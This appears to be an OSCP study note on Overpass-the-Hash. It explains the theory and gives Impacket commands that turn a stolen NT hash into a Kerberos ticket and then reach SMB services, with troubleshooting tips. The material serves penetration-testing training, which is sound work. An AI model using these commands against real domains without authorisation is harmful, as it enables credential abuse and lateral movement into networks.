# Overpass-the-Hash (Pass-the-Key)

## Objective
Use NTLM-derived key material to obtain a Kerberos ticket, then authenticate to a service using Kerberos.

## Minimal theory
Overpass-the-Hash uses the account's NT hash as an input to Kerberos key-based authentication (commonly via AES/RC4 key handling depending on account and tool support). Unlike classic PtH, the goal is to obtain a Kerberos TGT.

## Prerequisites
- Valid domain account and NT hash.
- Reachable KDC and correct domain/hostname resolution.
- Clock sufficiently synchronised.

## Execution

**Kali / Linux, Impacket**
```bash
# Request a TGT using the NT hash as the RC4 key.
impacket-getTGT '__DOMAIN_FQDN__/__USERNAME__' -hashes ':__NT_HASH__' -dc-ip __DC_IP__
# Set the cache path returned by getTGT for subsequent Kerberos tools.
export KRB5CCNAME=__TICKET_CACHE__
# Use the cached ticket against an SMB service.
impacket-smbclient '__DOMAIN_FQDN__/__USERNAME__'@__TARGET_HOST__ -k -no-pass
```

## Command breakdown
- `impacket-getTGT`: requests a Kerberos Ticket Granting Ticket.
- `-hashes`: supplies LM:NT hash material; empty LM field is shown before the colon.
- `-dc-ip`: KDC/DC address.
- `KRB5CCNAME`: environment variable pointing to the Kerberos credential cache.
- `-k`: use Kerberos authentication.
- `-no-pass`: do not prompt for a password.
- `__TICKET_CACHE__`: actual ccache file path printed by the tool.

## Verification
A successful TGT request creates a credential cache. Use `klist` to inspect cached tickets:
```bash
klist
```
Then verify access to an in-scope Kerberos service using its correct hostname/SPN.

## Troubleshooting
- **Clock skew**: synchronise time with the DC in the lab.
- **Cannot find KDC**: check DNS and `/etc/hosts`.
- **Ticket not found**: verify KRB5CCNAME points to the generated cache.
- **SPN/hostname mismatch**: use the service's FQDN rather than an IP where Kerberos requires a hostname.

## OSCP notes
Know the distinction: PtH uses NTLM hash authentication; overpass-the-hash uses hash-derived key material to obtain a Kerberos TGT. Tool behaviour and supported encryption types vary.

## References
- https://github.com/fortra/impacket
